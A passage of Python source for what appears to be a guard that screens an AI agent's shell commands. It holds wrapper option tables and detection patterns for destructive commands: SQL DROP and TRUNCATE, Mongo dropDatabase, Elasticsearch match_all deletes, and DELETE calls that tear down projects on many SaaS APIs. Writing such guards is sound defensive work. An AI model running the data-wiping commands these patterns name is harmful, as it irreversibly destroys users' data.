    "numactl": {"-i", "-p", "-m", "-N", "-C", "--interleave",
                "--preferred", "--preferred-many", "--membind",
                "--cpunodebind", "--physcpubind",
                "--weighted-interleave"},
    "setpriv": {"--reuid", "--regid", "--groups", "--securebits",
                "--inh-caps", "--ambient-caps", "--bounding-set",
                "--selinux-label", "--apparmor-profile",
                "--landlock-access"},
    "fakeroot": {"-i", "-s", "-l", "-f", "--load", "--save",
                 "--lib", "--faked"},
    "proxychains": {"-f"},
    "proxychains4": {"-f"},
    "dbus-run-session": {"--config-file", "--dbus-daemon"},
    "xvfb-run": {"-n", "-s", "-e", "-f", "-w", "-p", "--server-num",
                 "--server-args", "--error-file", "--auth-file",
                 "--wait", "--xauth-protocol"},
    "firejail": {"--profile", "--net", "--netns", "--chroot",
                 "--dns", "--hostname", "--machine-id", "--name",
                 "--seccomp"},
    "bwrap": {"--chdir", "--uid", "--gid", "--hostname",
              "--unsetenv", "--lock-file", "--sync-fd", "--info-fd",
              "--json-status-fd", "--block-fd", "--userns",
              "--userns2", "--pidns", "--cap-add", "--cap-drop",
              "--seccomp", "--add-seccomp-fd", "--exec-label",
              "--file-label", "--argv0", "--perms", "--size",
              "--dir", "--tmpfs", "--proc", "--dev", "--mqueue",
              "--overlay-src", "--tmp-overlay", "--remount-ro",
              "--args", "--userns-block-fd"},
    "proot": {"-r", "-w", "-b", "-q", "-k", "-R", "-S", "-i",
              "--rootfs", "--cwd", "--bind", "--qemu",
              "--kernel-release", "--change-id"},
    "capsh": {"--uid", "--gid", "--groups", "--keep", "--inh",
              "--amb", "--bound", "--seccomp"},
}
# Boolean long options per wrapper, so an abbreviated long option
# is only read as a value flag when it prefixes no boolean
# (`systemd-run --use` is --user, not an abbreviated --unit
# eating the command; `sudo --pr` prefixes both --prompt and
# --preserve-env and sudo itself rejects it as ambiguous).
_WRAPPER_BOOLEAN_FLAGS = {
    "sudo": {"--non-interactive", "--preserve-env", "--login",
             "--shell", "--background", "--stdin", "--askpass",
             "--bell", "--set-home", "--remove-timestamp",
             "--reset-timestamp", "--validate", "--list",
             "--edit", "--follow", "--help", "--version"},
    "env": {"--ignore-environment", "--null", "--debug", "--help",
            "--version"},
    "time": {"--verbose", "--portability", "--append", "--quiet",
             "--help", "--version"},
    "xargs": {"--null", "--no-run-if-empty", "--interactive",
              "--verbose", "--exit", "--open-tty", "--show-limits",
              "--help", "--version"},
    "timeout": {"--foreground", "--preserve-status", "--verbose",
                "--help", "--version"},
    "ionice": {"--ignore", "--terse", "--help", "--version"},
    "taskset": {"--pid", "--all-tasks", "--json", "--help",
                "--version"},
    "flock": {"--exclusive", "--shared", "--unlock", "--nonblock",
              "--verbose", "--close", "--help", "--version"},
    "watch": {"--no-title", "--differences", "--exec", "--beep",
              "--errexit", "--chgexit", "--color", "--help",
              "--version"},
    "systemd-run": {"--user", "--system", "--scope", "--pty",
                    "--pipe", "--quiet", "--wait", "--collect",
                    "--remain-after-exit", "--send-sighup",
                    "--help", "--version"},
    "unshare": {"--mount", "--uts", "--ipc", "--net", "--pid",
                "--user", "--cgroup", "--time", "--fork",
                "--kill-child", "--map-root-user",
                "--map-current-user", "--map-auto", "--keep-caps",
                "--mount-proc", "--kill-child", "--help",
                "--version"},
    "nsenter": {"--all", "--mount", "--uts", "--ipc", "--net",
                "--pid", "--user", "--cgroup", "--time",
                "--follow-context", "--preserve-credentials",
                "--root", "--wd", "--setuid", "--setgid",
                "--env", "--no-fork", "--help", "--version"},
    "chroot": {"--skip-chdir", "--help", "--version"},
    "runuser": {"--login", "--preserve-environment", "--fast",
                "--session-command", "--help", "--version"},
    "parallel": {"--keep-order", "--dry-run", "--verbose",
                 "--quote", "--tag", "--line-buffer", "--group",
                 "--ungroup", "--eta", "--bar", "--help",
                 "--version"},
    "wsl": {"--exec", "--help", "--version"},
    "pkexec": {"--disable-internal-agent", "--keep-cwd", "--help",
               "--version"},
    "chrt": {"--batch", "--fifo", "--rr", "--other", "--deadline",
             "--idle", "--pid", "--all-tasks", "--verbose",
             "--reset-on-fork", "--help", "--version"},
    "numactl": {"--localalloc", "--hardware", "--show", "--help",
                "--version"},
    "setpriv": {"--clear-groups", "--keep-groups", "--init-groups",
                "--no-new-privs", "--dump", "--help", "--version"},
    "fakeroot": {"--unknown-is-real", "--help", "--version"},
    "xvfb-run": {"--auto-servernum", "--listen-tcp", "--help"},
    "firejail": {"--private", "--overlay", "--help", "--version"},
    "bwrap": {"--unshare-all", "--unshare-user", "--unshare-ipc",
              "--unshare-pid", "--unshare-net", "--unshare-uts",
              "--unshare-cgroup", "--share-net", "--die-with-parent",
              "--new-session", "--as-pid-1", "--clearenv",
              "--unshare-user-try", "--unshare-cgroup-try",
              "--disable-userns", "--assert-userns-disabled",
              "--help", "--version"},
}
# Wrappers whose option parser accepts abbreviated long options
# (getopt_long). Manual parsers (bwrap, firejail, proot, capsh,
# xvfb-run, dbus-run-session) take exact spellings only, so an
# abbreviation there is an invalid invocation, not a value flag.
_WRAPPER_ABBREV_OK = {"sudo", "env", "time", "stdbuf", "xargs",
                      "timeout", "ionice", "taskset", "flock",
                      "watch", "systemd-run", "unshare", "nsenter",
                      "chroot", "runuser", "parallel", "wsl",
                      "pkexec", "nice", "chrt", "numactl", "setpriv",
                      "fakeroot"}
# bwrap options that take two (or three) separate values:
# `bwrap --ro-bind / / curl ...` runs curl, and eating only the
# first / leaves the second as a fake command head.
_WRAPPER_TWO_VALUE_FLAGS = {
    "bwrap": {"--bind", "--ro-bind", "--dev-bind", "--bind-try",
              "--ro-bind-try", "--dev-bind-try", "--bind-data",
              "--ro-bind-data", "--symlink", "--setenv", "--file",
              "--bind-fd", "--ro-bind-fd", "--chmod"},
}
_WRAPPER_THREE_VALUE_FLAGS = {
    "bwrap": {"--overlay", "--ro-overlay"},
}
_SYSTEM_FILE_DIRS = ("/etc/", "/boot/", "/bin/", "/sbin/")
# DROP OWNED BY drops every object a role owns in the current
# database, a whole-owner wipe spelled without naming a table.
_SQL_DROP_RE = re.compile(
    r"(?i)\bdrop(?:\s|/\*.*?\*/)+"
    r"(table|database|schema|keyspace|owned(?:\s|/\*.*?\*/)+by)\b")
# Whole-table wipes that keep the schema: TRUNCATE [TABLE] t and
# DELETE FROM t with no WHERE (SQLite has no TRUNCATE, the
# unscoped DELETE is its form). A WHERE true / 1=1 with nothing
# after it is the same wipe spelled scoped. The TRUNCATE(x, d)
# numeric function and a DELETE with a real predicate stay
# allowed; the identifier after TRUNCATE must not be a call.
_SQL_TRUNCATE_RE = re.compile(
    r"(?i)\btruncate(?:\s|/\*.*?\*/)+(?:table(?:\s|/\*.*?\*/)+)?"
    r'["\'`\[]?[\w.]+["\'`\]]?(?!\s*\()')
_SQL_DELETE_FROM_RE = re.compile(
    r"(?i)\bdelete(?:\s|/\*.*?\*/)+from\b")
# MySQL multi-table form names its targets before FROM:
# DELETE t FROM t, DELETE t.* FROM t, DELETE t, u FROM t JOIN u.
_SQL_DELETE_MULTI_RE = re.compile(
    r"(?i)\bdelete(?:\s|/\*.*?\*/)+(?!from\b)"
    r"[\w.*,`\"\[\]\s]+?\bfrom\b")
_SQL_WHERE_RE = re.compile(r"(?i)\bwhere\b")
_SQL_WHERE_TRUE_RE = re.compile(
    r"(?i)\bwhere\s+(?:true|1\s*=\s*1|1)\s*(?:;|'|\"|$)")
# A LIMIT caps how many rows a DELETE can take, so a capped
# delete is scoped work even with no WHERE (MySQL batch purge).
_SQL_LIMIT_RE = re.compile(r"(?i)\blimit\s+\d+")
# Mongo collection wipes live in the eval string like
# dropDatabase: db.users.drop() (getCollection and bracket
# spellings included), an empty-filter deleteMany/remove, an
# empty-filter updateMany/update (every document rewritten),
# and runCommand({drop: ...}). A real filter, deleteOne /
# updateOne, dropIndex (rebuildable), and reads stay allowed.
_MONGO_WIPE_RE = re.compile(
    r"dropDatabase\s*\("
    r"|\.drop\s*\("
    r"|\.(?:deleteMany|remove|updateMany|update)"
    r"\s*\(\s*\{\s*\}"
    r"|runCommand\s*\(\s*\{\s*drop\s*:")

# HBase shell table wipes: truncate/truncate_preserve empty the
# table, drop deletes it, drop_all drops every table matching
# the regex. The quoted table argument is what separates these
# from mentions; disable alone is reversible and deleteall with
# a row key is one scoped row, so neither is in the pattern.
_HBASE_WIPE_RE = re.compile(
    r"\b(?:truncate(?:_preserve)?|drop_all|drop)"
    r"\s+['\"]")
# Elasticsearch/OpenSearch wipes over HTTP: DELETE /<index>
# drops the whole index, and _delete_by_query /
# _update_by_query with a match_all body empties or rewrites
# every document. A bare DELETE /<name> is only judged on an
# Elasticsearch-shaped host (port 9200, a managed suffix, or
# an elasticsearch/opensearch host label), so a generic REST
# DELETE stays allowed; the _delete_by_query, _update_by_query,
# and _data_stream endpoints are specific enough on any host.
# One document (_doc/<id>), a scoped query, _close, and
# template/policy/alias config deletes stay allowed.
_ES_MATCH_ALL_RE = re.compile(r'"match_all"\s*:\s*\{\s*\}')


def _es_http_wipe(cmd: str, args: list[str], stage: str) -> bool:
    method = None
    has_data = False
    i = 0
    while i < len(args):
        a = args[i]
        if a in ("-X", "--request", "--method") and i + 1 < len(args):
            method = args[i + 1].upper()
            i += 2
            continue
        if a.startswith(("--request=", "--method=")):
            method = a.split("=", 1)[1].upper()
        elif a.startswith("-X") and len(a) > 2:
            method = a[2:].upper()
        elif a in ("-d", "--data", "--data-raw", "--data-binary",
                   "--data-ascii", "--data-urlencode") \
                or a.startswith(("--data=", "--data-raw=",
                                 "--data-binary=")):
            has_data = True
        i += 1
    if cmd in ("http", "https") and args \
            and args[0].upper() in ("GET", "POST", "PUT", "DELETE",
                                    "PATCH", "HEAD"):
        method = args[0].upper()
    if method is None and has_data:
        method = "POST"
    for a in args:
        if a.startswith(("-", "{")) or "/" not in a:
            continue
        url = a.split("://", 1)[-1]
        hostport, _, rest = url.partition("/")
        host = hostport.rsplit("@", 1)[-1].lower()
        path = rest.split("?", 1)[0].strip("/")
        segments = [s for s in path.split("/") if s]
        if not segments:
            continue
        hostname = host.rsplit(":", 1)[0] \
            if host.rsplit(":", 1)[-1].isdigit() else host
        es_host = host.endswith(":9200") \
            or hostname.endswith((".es.amazonaws.com",
                                  ".elastic-cloud.com")) \
            or "elasticsearch" in hostname.split(".") \
            or "opensearch" in hostname.split(".")
        if method == "DELETE" and (
                (es_host and len(segments) == 1
                 and (not segments[0].startswith("_")
                      or segments[0] == "_all"))
                or (len(segments) == 2
                    and segments[0] == "_data_stream")):
            return True
        if method == "POST" and segments[-1] in (
                "_delete_by_query", "_update_by_query") \
                and _ES_MATCH_ALL_RE.search(stage):
            return True
    return False


# Search and vector database wipes over HTTP, the same shape
# as the Elasticsearch forms above: dropping a whole
# collection, index, class, or database, or deleting every
# document in one. Each form needs a database-shaped host
# (the service's default port, a host label naming it, or its
# managed suffix) or an endpoint specific enough on its own
# (Milvus vectordb drop), so a generic REST DELETE of a
# /collections/<id> or /indexes/<id> resource stays allowed.
# One document, a scoped delete query, and reads stay allowed.
_SOLR_DELETE_ALL_RE = re.compile(
    r"<delete>\s*<query>\s*\*:\*\s*</query>"
    r'|"delete"\s*:\s*\{\s*"query"\s*:\s*"\*:\*"')
_DGRAPH_DROP_RE = re.compile(
    r'"drop_all"\s*:\s*true'
    r'|"drop_op"\s*:\s*"(?:DATA|ALL)"', re.I)


def _http_db_wipe(cmd: str, args: list[str], stage: str) -> bool:
    if _es_http_wipe(cmd, args, stage):
        return True
    method = None
    has_data = False
    i = 0
    while i < len(args):
        a = args[i]
        if a in ("-X", "--request", "--method") and i + 1 < len(args):
            method = args[i + 1].upper()
            i += 2
            continue
        if a.startswith(("--request=", "--method=")):
            method = a.split("=", 1)[1].upper()
        elif a.startswith("-X") and len(a) > 2:
            method = a[2:].upper()
        elif a in ("-d", "--data", "--data-raw", "--data-binary",
                   "--data-ascii", "--data-urlencode",
                   "--post-data", "--body-data") \
                or a.startswith(("--data=", "--data-raw=",
                                 "--data-binary=", "--post-data=",
                                 "--body-data=")):
            has_data = True
        i += 1
    if cmd in ("http", "https") and args \
            and args[0].upper() in ("GET", "POST", "PUT", "DELETE",
                                    "PATCH", "HEAD"):
        method = args[0].upper()
    if method is None and has_data:
        method = "POST"
    for a in args:
        if a.startswith(("-", "{", "<")) or "/" not in a:
            continue
        url = a.split("://", 1)[-1]
        hostport, _, rest = url.partition("/")
        host = hostport.rsplit("@", 1)[-1].lower()
        path, _, query = rest.partition("?")
        segments = [s for s in path.strip("/").split("/") if s]
        if not segments:
            continue
        hostname = host.rsplit(":", 1)[0] \
            if host.rsplit(":", 1)[-1].isdigit() else host
        port = host.rsplit(":", 1)[-1] \
            if host.rsplit(":", 1)[-1].isdigit() else ""
        labels = hostname.split(".")

        def shaped(default_port: str, *names: str) -> bool:
            return port == default_port \
                or any(name in labels for name in names)

        delete = method == "DELETE"
        # Qdrant (6333) and Typesense (8108) drop a collection
        # with DELETE /collections/<name>. Behind a proxy on
        # a generic host, Qdrant's documented api-key header
        # is the signal; the bare path stays allowed.
        if delete and len(segments) == 2 \
                and segments[0] == "collections" \
                and (shaped("6333", "qdrant")
                     or shaped("8108", "typesense")
                     or re.search(r"\bapi-key\s*:", stage, re.I)):
            return True
        # Typesense truncate: DELETE
        # /collections/<name>/documents?truncate=true removes
        # every document while keeping the collection and
        # schema (official Typesense docs), the Meilisearch
        # delete-all-documents shape below. A scoped
        # filter_by delete-by-query and one document stay
        # allowed, as does truncate=false.
        if delete and len(segments) == 3 \
                and segments[0] == "collections" \
                and segments[2] == "documents" \
                and shaped("8108", "typesense") \
                and re.search(r"(?:^|&)truncate=true(?:&|$)",
                              query, re.I):
            return True
        # Meilisearch (7700): DELETE /indexes/<name> drops the
        # index, DELETE .../documents empties it. Pinecone is
        # the same /indexes/<name> shape on pinecone.io.
        if delete and segments[0] == "indexes" \
                and len(segments) in (2, 3) \
                and (len(segments) == 2
                     or segments[2] == "documents") \
                and (shaped("7700", "meilisearch", "meili")
                     or (len(segments) == 2
                         and hostname.endswith(".pinecone.io"))):
            return True
        # Pinecone data plane: POST /vectors/delete with
        # deleteAll true wipes every vector in the named
        # namespace (often the whole index in practice),
        # the Algolia clear shape. Ids/filter deletes on
        # the same host stay allowed.
        if method == "POST" \
                and segments == ["vectors", "delete"] \
                and hostname.endswith(".pinecone.io") \
                and re.search(r'"deleteAll"\s*:\s*true', stage):
            return True
        # Algolia: DELETE /1/indexes/<name> drops the index
        # with all records, rules, settings, and synonyms,
        # POST /1/indexes/<name>/clear deletes all records.
        # Write host is <appId>.algolia.net; the fallback
        # write hosts are <appId>-1/2/3.algolianet.com.
        # Single-record deletes and search stay allowed.
        if hostname.endswith((".algolia.net",
                              ".algolianet.com")) \
                and len(segments) >= 3 \
                and segments[:2] == ["1", "indexes"] \
                and (delete and len(segments) == 3
                     or method == "POST" and len(segments) == 4
                     and segments[3] == "clear"):
            return True
        # Cloudinary: DELETE
        # /v1_1/<cloud>/resources/<resource_type>/tags/<tag>
        # deletes every asset with that tag, permanently.
        # The selector form DELETE
        # /v1_1/<cloud>/resources/<resource_type>/<type>
        # gates only with an all=true or prefix= selector
        # visible in the query or body; an explicit
        # public_ids list is routine asset cleanup and
        # stays allowed, as do single-asset destroys and
        # generic-host lookalikes. The cld
        # delete_resources_by_prefix CLI form gates in
        # the CLI table.
        if delete and hostname == "api.cloudinary.com" \
                and len(segments) >= 5 \
                and segments[0] == "v1_1" \
                and segments[2] == "resources" \
                and ((len(segments) == 6
                      and segments[4] == "tags")
                     or (len(segments) == 5
                         and re.search(
                             r"(?<![\w\]-])"
                             r"(?:all=true|prefix=)"
                             r'|"all"\s*:\s*true'
                             r'|"prefix"\s*:',
                             stage, re.I))):
            return True
        # Astronomer Astro: DELETE
        # /v1/organizations/<org>/deployments/<id>
        # deletes the Deployment and immediately all
        # infrastructure assigned to it, and DELETE
        # .../clusters/<id> deletes the whole cluster.
        # The legacy /platform/v1beta1/ prefix carries
        # the same resources. Exact terminal on
        # api.astronomer.io only; workspace delete
        # (blocked while Deployments are active),
        # bundle/agent/token deletes, creates, and
        # reads stay allowed. The astro deployment
        # delete CLI form gates in the CLI table.
        if delete and hostname == "api.astronomer.io" \
                and ((len(segments) == 5
                      and segments[0] == "v1"
                      and segments[1] == "organizations"
                      and segments[3] in ("deployments",
                                          "clusters"))
                     or (len(segments) == 6
                         and segments[:2] == ["platform",
                                              "v1beta1"]
                         and segments[2] == "organizations"
                         and segments[4] in ("deployments",
                                             "clusters"))):
            return True
        # Activepieces Cloud: DELETE
        # /api/v1/projects/<id> deletes the whole
        # project estate (flows, connections, runs);
        # platform-admin only, hard cleanup follows.
        # Exact terminal on cloud.activepieces.com
        # only: the self-hosted form is a generic path
        # shape with high benign false-positive risk
        # on arbitrary hosts and stays a known gap.
        # Single flow, project-member, and template
        # deletes, creates, and reads stay allowed,
        # as do single Zap deletes on Zapier.
        if delete and hostname == "cloud.activepieces.com" \
                and len(segments) == 4 \
                and segments[:3] == ["api", "v1", "projects"]:
            return True
        # Mailgun / Postmark / Resend email teardown:
        # DELETE /v3/domains/<name> on the Mailgun
        # regional API hosts deletes the sending
        # domain (the v4 domains API has no delete;
        # DELETE stays on v3), DELETE
        # /servers/<id> and /domains/<id> on
        # api.postmarkapp.com permanently delete the
        # server with all message streams and
        # activity, or the sending domain, and
        # DELETE /domains/<uuid> on api.resend.com
        # permanently removes the sending domain with
        # no restore. Exact terminal, host-pinned:
        # the /domains/<id> shape is generic, so the
        # host pin is load-bearing. Credential,
        # webhook, sender-signature, stream-archive,
        # api-key, broadcast, and contact deletes,
        # creates, reads, and generic-host lookalikes
        # stay allowed.
        if delete and hostname in ("api.mailgun.net",
                                   "api.eu.mailgun.net",
                                   "api.au.mailgun.net") \
                and len(segments) == 3 \
                and segments[:2] == ["v3", "domains"]:
            return True
        if delete and hostname == "api.postmarkapp.com" \
                and len(segments) == 2 \
                and segments[0] in ("servers", "domains") \
                and segments[1].isdigit():
            return True
        if delete and hostname == "api.resend.com" \
                and len(segments) == 2 \
                and segments[0] == "domains" \
                and re.fullmatch(
                    r"[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-"
                    r"[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-"
                    r"[0-9a-fA-F]{12}", segments[1]):
            return True
        # DatoCMS / Storyblok CMS teardown:
        # DELETE /sites/<id> on site-api.datocms.com
        # deletes a whole DatoCMS project (Dashboard
        # API, experimental but live), POST
        # /organizations/<id>/destroy destroys the
        # organization, and POST /account/destroy
        # deletes the account; the password/OTP body
        # does not make them safe for an agent to
        # fire. DELETE /v1/spaces/<numeric id> on
        # the Storyblok management hosts (EU mapi,
        # US/CA/AP api-<region>, CN
        # app.storyblokchina.cn, per the official
        # region helper) deletes the whole space,
        # cannot be undone. Exact terminal,
        # host-pinned: the /sites/<id> and
        # /v1/spaces/<id> shapes are generic.
        # Sandbox environment deletes, bulk item
        # destroy, story/component/asset/webhook
        # deletes, creates, updates, reads, and
        # generic-host lookalikes stay allowed.
        if hostname == "site-api.datocms.com" and (
                (delete and len(segments) == 2
                 and segments[0] == "sites")
                or (method == "POST"
                    and len(segments) == 3
                    and segments[0] == "organizations"
                    and segments[2] == "destroy")
                or (method == "POST"
                    and segments == ["account", "destroy"])):
            return True
        if delete and hostname in (
                "mapi.storyblok.com",
                "api-us.storyblok.com",
                "api-ca.storyblok.com",
                "api-ap.storyblok.com",
                "app.storyblokchina.cn") \
                and len(segments) == 3 \
                and segments[:2] == ["v1", "spaces"] \
                and segments[2].isdigit():
            return True
        # Sanity / Contentful CMS teardown (HTTP
        # forms; the CLIs already gate): DELETE
        # /<vYYYY-MM-DD>/projects/<id>/datasets/<name>
        # on api.sanity.io deletes the whole dataset
        # and every document in it, DELETE
        # /spaces/<id> on api.contentful.com or
        # api.eu.contentful.com deletes the space
        # and all its resources and cannot be
        # undone, and DELETE
        # /spaces/<id>/environments/<env> deletes
        # the whole environment. Exact terminal,
        # host-pinned: the /spaces/<id> shape is
        # generic. Dataset-alias, token, entry,
        # asset, content-type, and api-key deletes,
        # creates, updates, reads, and generic-host
        # lookalikes stay allowed. Directus
        # collection delete stays a known gap: no
        # host to pin on a self-hosted install.
        if delete and hostname == "api.sanity.io" \
                and len(segments) == 5 \
                and re.fullmatch(
                    r"v\d{4}-\d{2}-\d{2}", segments[0]) \
                and segments[1] == "projects" \
                and segments[3] == "datasets":
            return True
        if delete and hostname in (
                "api.contentful.com",
                "api.eu.contentful.com") and (
                (len(segments) == 2
                 and segments[0] == "spaces")
                or (len(segments) == 4
                    and segments[0] == "spaces"
                    and segments[2] == "environments")):
            return True
        # Contentstack / Kontent.ai CMS teardown:
        # DELETE /v3/stacks on a Contentstack CMA
        # regional host deletes the whole stack
        # (identified by the api_key header, so no
        # id in the path), and DELETE
        # /v3/stacks/branches/<uid> deletes a
        # branch and all content within it.
        # DELETE /v2/projects/<id> on
        # manage.kontent.ai deletes the whole
        # environment (the id is an environment
        # id despite the projects path). Exact
        # terminal, host-pinned: the bare
        # collection DELETE shape is generic.
        # Entry, asset, content-type, environment,
        # token, item, and webhook deletes,
        # creates, updates, reads, and generic-host
        # lookalikes stay allowed.
        if delete and hostname in (
                "api.contentstack.io",
                "eu-api.contentstack.com",
                "au-api.contentstack.com",
                "azure-na-api.contentstack.com",
                "azure-eu-api.contentstack.com",
                "gcp-na-api.contentstack.com",
                "gcp-eu-api.contentstack.com") and (
                segments == ["v3", "stacks"]
                or (len(segments) == 4
                    and segments[:3] == [
                        "v3", "stacks", "branches"])):
            return True
        if delete and hostname == "manage.kontent.ai" \
                and len(segments) == 3 \
                and segments[:2] == ["v2", "projects"]:
            return True
        # BigCommerce / Coda teardown: DELETE
        # /stores/<hash>/v2/customers on
        # api.bigcommerce.com deletes all
        # customers by default (up to 100 per
        # batch) unless an id filter narrows it;
        # the V3 form requires id:in and no-ops
        # without one, so only the unfiltered V2
        # form gates. DELETE /apis/v1/docs/<id>
        # on coda.io or docs.superhuman.com
        # (Superhuman Docs rebrand, same API)
        # deletes the whole doc with every page,
        # table, and row. Exact terminal,
        # host-pinned. Single customer, product,
        # and category deletes, filtered bulk
        # deletes, Coda page/row/permission/
        # publish deletes, creates, updates,
        # reads, and generic-host lookalikes
        # stay allowed.
        if delete and hostname == "api.bigcommerce.com" \
                and len(segments) == 4 \
                and segments[0] == "stores" \
                and segments[2:] == ["v2", "customers"] \
                and not re.search(
                    r"(?:^|&)id(?::in)?=", query) \
                and not re.search(
                    r'"id"\s*:', stage):
            return True
        if delete and hostname in (
                "coda.io", "docs.superhuman.com") \
                and len(segments) == 4 \
                and segments[:3] == ["apis", "v1", "docs"]:
            return True
        # Honeybadger / Raygun teardown: DELETE
        # /v3/projects/<id> (and the v2 form) on
        # app.honeybadger.io permanently deletes
        # the project and all its data. DELETE
        # /v3/applications/<id> on api.raygun.com
        # deletes the whole application (separate
        # applications:delete scope, no API
        # confirmation; verified in the official
        # Raygun OpenAPI spec). Exact terminal,
        # host-pinned. Honeybadger integration,
        # site, environment, fault, check-in,
        # dashboard, and deploy deletes, Raygun
        # deployment and source-map deletes,
        # creates, updates, reads, and
        # generic-host lookalikes stay allowed.
        # Airbrake has no verified project-delete
        # API, so nothing gates for it.
        if delete and hostname == "app.honeybadger.io" \
                and len(segments) == 3 \
                and segments[0] in ("v2", "v3") \
                and segments[1] == "projects":
            return True
        if delete and hostname == "api.raygun.com" \
                and len(segments) == 3 \
                and segments[:2] == ["v3", "applications"]:
            return True
        # Novu / Knock notification teardown:
        # DELETE /v1/environments/<id> on
        # api.novu.co or eu.api.novu.co is
        # irreversible and removes the
        # environment and all its associated
        # data. DELETE /v1/environments/<slug>
        # on control.knock.app or
        # control.eu.knock.app deletes a
        # user-created environment, revokes
        # every API key in it first, deletes
        # all its branches, and cannot be
        # restored (Knock-defined environments
        # are refused server-side, which does
        # not make a custom-environment wipe
        # safe to fire). Exact terminal,
        # host-pinned. Novu workflow,
        # integration, subscriber, layout, and
        # message deletes, Knock branch and
        # workflow deletes, Courier tenant
        # deletes (profiles and preferences
        # survive, tenant recreatable; no
        # workspace delete verified), creates,
        # reads, and generic-host lookalikes
        # stay allowed. Self-hosted Novu stays
        # a known gap (arbitrary hostname).
        if delete and hostname in (
                "api.novu.co", "eu.api.novu.co",
                "control.knock.app",
                "control.eu.knock.app") \
                and len(segments) == 3 \
                and segments[:2] == [
                    "v1", "environments"]:
            return True
        # Mapbox dataset / tileset-source
        # teardown: DELETE
        # /datasets/v1/<username>/<dataset_id>
        # on api.mapbox.com deletes the
        # dataset and all features in it,
        # and DELETE
        # /tilesets/v1/sources/<username>/<id>
        # permanently deletes a tileset
        # source and all its files, not
        # recoverable (official Datasets and
        # Mapbox Tiling Service docs). Exact
        # terminal, host-pinned. Mux
        # single-asset deletes and Vimeo
        # single-video deletes stay allowed
        # (single named media item, routine
        # lifecycle; no environment or
        # account delete API form verified
        # for either), as do Mapbox tileset
        # deletes (derived artifact, source
        # data survives), changeset, token,
        # feature, style, and font deletes,
        # creates, reads, and generic-host
        # lookalikes.
        if delete and hostname == "api.mapbox.com" \
                and ((len(segments) == 4
                      and segments[:2] == [
                          "datasets", "v1"])
                     or (len(segments) == 5
                         and segments[:3] == [
                             "tilesets", "v1",
                             "sources"])):
            return True
        # Help Scout / Gorgias support
        # teardown: DELETE /v2/customers/<id>
        # on api.helpscout.net hard-deletes
        # the customer plus microsurvey
        # responses and every conversation
        # they participated in, no undo
        # (official Mailbox API docs).
        # DELETE /api/customers on
        # <subdomain>.gorgias.com is the bulk
        # form, permanently deleting every
        # customer in the ID list. Exact
        # terminal, host-pinned. Help Scout
        # conversation, organization, and
        # customer sub-resource deletes,
        # Gorgias single customer, ticket,
        # and macro deletes and merge,
        # Freshdesk ticket, contact, and
        # company deletes (trash and soft
        # delete with restore windows; no
        # bulk or account delete API form
        # verified), creates, reads, and
        # generic-host lookalikes stay
        # allowed.
        if delete and hostname == "api.helpscout.net" \
                and len(segments) == 3 \
                and segments[:2] == ["v2", "customers"]:
            return True
        if delete and hostname.endswith(".gorgias.com") \
                and segments == ["api", "customers"]:
            return True
        # Typebot forms teardown: DELETE
        # /api/v1/workspaces/<id> on
        # app.typebot.io deletes the whole
        # workspace estate, with no trash or
        # restore form documented (official
        # API docs, verified at ship). Exact
        # terminal, host-pinned; self-hosted
        # Typebot stays ungated because the
        # path shape is generic. Tally and
        # Fillout workspace and form deletes
        # are trash with restore windows and
        # Fillout has no form-delete API form
        # at all, so neither gates. Typebot
        # single-bot, per-bot results, and
        # folder deletes, creates, reads,
        # and generic-host lookalikes stay
        # allowed.
        if delete and hostname == "app.typebot.io" \
                and len(segments) == 4 \
                and segments[:3] == ["api", "v1",
                                     "workspaces"]:
            return True
        # Dropbox Sign teardown: POST
        # /v3/template/delete/<template_id>
        # completely deletes the template,
        # POST /v3/signature_request/remove/
        # <signature_request_id> removes
        # access to a completed request and
        # is not reversible, DELETE
        # /v3/team/destroy deletes the team,
        # and DELETE /v3/api_app/<client_id>
        # deletes an owned API app, all on
        # api.hellosign.com (official API
        # docs, verified at ship). Exact
        # terminal and host-pinned, method
        # included, so reads on the same
        # paths stay allowed. Template
        # reads and remove_user,
        # signature_request cancel, send,
        # and update, team remove_member
        # and settings, api_app reads and
        # updates, creates, and
        # generic-host lookalikes stay
        # allowed.
        if hostname == "api.hellosign.com" and (
                (method == "POST"
                 and len(segments) == 4
                 and segments[:3] in (
                     ["v3", "template", "delete"],
                     ["v3", "signature_request",
                      "remove"]))
                or (delete
                    and segments == ["v3", "team",
                                     "destroy"])
                or (delete and len(segments) == 3
                    and segments[:2] == ["v3",
                                         "api_app"])):
            return True
        # Attio and Close CRM teardown:
        # DELETE /v2/objects/<object> on
        # api.attio.com deletes a custom
        # object along with all of its
        # records, destructive and cannot
        # be undone, and DELETE
        # /v2/activities/<activity> deletes
        # the activity along with all of
        # its records (official Attio docs,
        # verified at scope). POST
        # /api/v1/bulk_action/delete/ on
        # api.close.com starts a
        # query-driven bulk delete that can
        # target the whole matching lead
        # set in one call, not an ID list
        # (official Close docs). Exact
        # terminal and host-pinned, method
        # included. Attio single-record,
        # list-entry, note, task, and
        # webhook deletes, Close single
        # lead, contact, and opportunity
        # deletes, bulk email and edit,
        # reads, and generic-host
        # lookalikes stay allowed.
        # Pipedrive stays ungated: its bulk
        # deletes are ID-list soft deletes
        # with a 30-day restore.
        if ((delete and hostname == "api.attio.com"
                and len(segments) == 3
                and segments[0] == "v2"
                and segments[1] in ("objects",
                                    "activities"))
                or (method == "POST"
                    and hostname == "api.close.com"
                    and segments == ["api", "v1",
                                     "bulk_action",
                                     "delete"])):
            return True
        # Replicate and EasyPost teardown:
        # DELETE /v1/models/<owner>/<name>/
        # versions/<version_id> on
        # api.replicate.com deletes the
        # model version and all associated
        # predictions including all output
        # files (official Replicate docs,
        # verified at scope). DELETE
        # /v2/users/<id> on api.easypost.com
        # removes a child sub-account with
        # its own carrier credentials,
        # analytics, and reports, with no
        # restore documented (official
        # EasyPost docs). Exact terminal
        # and host-pinned, method included.
        # Replicate model delete (private
        # only, zero versions left),
        # deployment and file deletes,
        # EasyPost carrier-account, webhook,
        # and tracker deletes, reads, and
        # generic-host lookalikes stay
        # allowed. Shippo stays ungated:
        # no account teardown API form.
        if delete and (
                (hostname == "api.replicate.com"
                 and len(segments) == 6
                 and segments[0] == "v1"
                 and segments[1] == "models"
                 and segments[4] == "versions")
                or (hostname == "api.easypost.com"
                    and len(segments) == 3
                    and segments[:2] == ["v2",
                                         "users"])):
            return True
        # Vonage, Bird, and Plivo teardown:
        # DELETE /v2/applications/<id> on
        # api.nexmo.com deletes the Vonage
        # application container binding
        # voice/messaging capabilities and
        # numbers, no restore documented
